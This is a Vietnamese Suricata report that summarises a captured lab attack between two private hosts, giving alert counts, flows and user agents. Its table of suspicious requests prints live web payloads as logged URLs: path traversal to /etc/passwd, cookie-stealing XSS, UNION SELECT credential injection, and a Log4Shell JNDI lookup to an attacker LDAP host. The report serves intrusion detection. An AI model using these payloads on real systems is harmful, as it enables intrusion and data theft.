# Tóm tắt phân tích PCAP bằng Suricata

| Loại sự kiện | Số lượng |
|---|---|
| flow | 1086 |
| ssh | 53 |
| fileinfo | 34 |
| http | 33 |
| alert | 31 |

## Cảnh báo theo luật

| Lần đầu | SID | Luật | Nguồn → Đích:cổng | Số lần |
|---|---|---|---|---|
| 21:05:07 | 1000001 | LAB RECON Quet cong TCP SYN | 172.22.0.2 → 172.22.0.5:534 | 2 |
| 21:05:18 | 1000008 | LAB RECON Do file nhay cam (.env/.git) | 172.22.0.2 → 172.22.0.5:80 | 3 |
| 21:05:18 | 1000003 | LAB SCAN User-Agent cong cu quet (Nikto) | 172.22.0.2 → 172.22.0.5:80 | 20 |
| 21:05:18 | 1000004 | LAB WEB SQL Injection UNION SELECT | 172.22.0.2 → 172.22.0.5:80 | 2 |
| 21:05:18 | 1000005 | LAB WEB XSS the script trong URI | 172.22.0.2 → 172.22.0.5:80 | 1 |
| 21:05:18 | 1000006 | LAB WEB Path Traversal /etc/passwd | 172.22.0.2 → 172.22.0.5:80 | 1 |
| 21:05:18 | 1000007 | LAB EXPLOIT Log4Shell JNDI trong request | 172.22.0.2 → 172.22.0.5:80 | 1 |
| 21:07:42 | 1000002 | LAB BRUTE-FORCE Nhieu ket noi SSH tu mot nguon | 172.22.0.2 → 172.22.0.5:22 | 1 |

## Số cổng đích khác nhau theo cặp máy (dấu hiệu quét cổng)

| Nguồn → Đích | Số cổng |
|---|---|
| 172.22.0.2 → 172.22.0.5 | 1000 |

## Kết nối nhiều nhất

| Nguồn → Đích:cổng | Số flow |
|---|---|
| 172.22.0.2 → 172.22.0.5:22 | 54 |
| 172.22.0.2 → 172.22.0.5:80 | 34 |
| 172.22.0.2 → 172.22.0.5:266 | 1 |
| 172.22.0.2 → 172.22.0.5:596 | 1 |
| 172.22.0.2 → 172.22.0.5:975 | 1 |
| 172.22.0.2 → 172.22.0.5:327 | 1 |
| 172.22.0.2 → 172.22.0.5:577 | 1 |
| 172.22.0.2 → 172.22.0.5:550 | 1 |

## User-Agent HTTP

| User-Agent | Số request |
|---|---|
| Mozilla/5.0 (Nikto/2.5.0) | 20 |
| curl/8.5.0 | 5 |
| - | 4 |
| Mozilla/5.0 (compatible; Nmap Scripting Engine; https://nmap.org/book/nse.html) | 4 |

## Request đáng ngờ

| Thời điểm | Mã trả về | URL |
|---|---|---|
| 21:05:18 | 404 | `/.git/config` |
| 21:05:18 | 404 | `/download?file=../../../../etc/passwd` |
| 21:05:18 | 404 | `/.env` |
| 21:05:18 | 404 | `/search?q=%3Cscript%3Ealert(document.cookie)%3C/script%3E` |
| 21:05:18 | 200 | `/?x=${jndi:ldap://kali:1389/a}` |
| 21:05:18 | 404 | `/index.html?id=1%27%20UNION%20SELECT%20username,password%20FROM%20users--` |
| 21:05:18 | 404 | `/index.html?id=1%20AND%201=1%20UNION%20SELECT%20null,version()--` |
